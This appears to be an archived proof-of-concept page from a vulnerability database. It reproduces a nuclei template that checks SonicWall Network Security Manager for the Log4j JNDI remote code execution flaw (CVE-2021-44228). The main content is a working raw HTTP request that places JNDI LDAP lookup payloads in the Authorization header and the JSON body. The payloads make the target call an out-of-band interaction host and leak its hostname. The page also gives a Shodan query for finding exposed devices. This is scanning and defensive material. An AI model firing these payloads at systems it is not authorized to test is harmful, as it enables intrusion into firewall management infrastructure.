---
title: 'sonicwall-nsm-log4j-rce: Sonicwall NSM - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: sonicwall
product: Sonicwall NSM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sonicwall-nsm-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/bG_6-Zq0Dh1_NgcwB5pqZtT1YgS6u6ZmWAcfM7ddJQldNZpYB20AwXFZOqHyAqSwFoawdR7k24Avr-pvELXM6QFjP7OK2L39_NdDAvC1xBhm7V1qfv6yuMhE2nCn
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sonicwall-nsm-log4j-rce.yaml
- https://psirt.global.sonicwall.com/vuln-detail/snwlid-2021-0032
- https://www.sonicwall.com/blog/apache-log4j-rce-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# sonicwall-nsm-log4j-rce: Sonicwall NSM - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bG_6-Zq0Dh1_NgcwB5pqZtT1YgS6u6ZmWAcfM7ddJQldNZpYB20AwXFZOqHyAqSwFoawdR7k24Avr-pvELXM6QFjP7OK2L39_NdDAvC1xBhm7V1qfv6yuMhE2nCn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sonicwall NSM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sonicwall NSM is susceptible to Log4j JNDI remote code execution. SonicWall Network Security Manager (NSM) allows you to centrally orchestrate all firewall operations error-free, see and manage threats and risks across your firewall ecosystem from one place, and stay connected and compliant.

## PoC

```yaml
id: sonicwall-nsm-log4j-rce

info:
  name: Sonicwall NSM - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Sonicwall NSM is susceptible to Log4j JNDI remote code execution. SonicWall Network Security Manager (NSM) allows you to centrally orchestrate all firewall operations error-free, see and manage threats and risks across your firewall ecosystem from one place, and stay connected and compliant.
  reference:
    - https://psirt.global.sonicwall.com/vuln-detail/SNWLID-2021-0032
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:sonicwall:network_security_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"SonicWall Network Security"
    product: network_security_manager
    vendor: sonicwall
  tags: cve,cve2021,rce,jndi,log4j,sonicwall,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /api/sonicos/auth HTTP/1.1
        Host: {{Hostname}}
        X-Snwl-Timer: no-reset
        Authorization: Digest username="${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/}", realm="admin-users@x.x.x.x", uri="/api/sonicos/auth", algorithm=SHA-256
        Content-Type: application/json
        Accept: application/json, text/plain, /
        X-Snwl-Api-Scope: extended
        Origin: {{RootURL}}
        Referer: {{RootURL}}

        {"override":false,"snwl":"${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100ebae432de405aca7dd0c4590ec1b187194fea127a13f72983a06e07ef125b7c202201dfd3dcfcc470c29370f5cf5ee9534c119624e1945df36c0dec0967992ea288b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sonicwall-nsm-log4j-rce-sonicwall-nsm-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_sonicwall-nsm-log4j-rce-sonicwall-nsm-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sonicwall-nsm-log4j-rce.yaml
- https://psirt.global.sonicwall.com/vuln-detail/snwlid-2021-0032
- https://www.sonicwall.com/blog/apache-log4j-rce-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
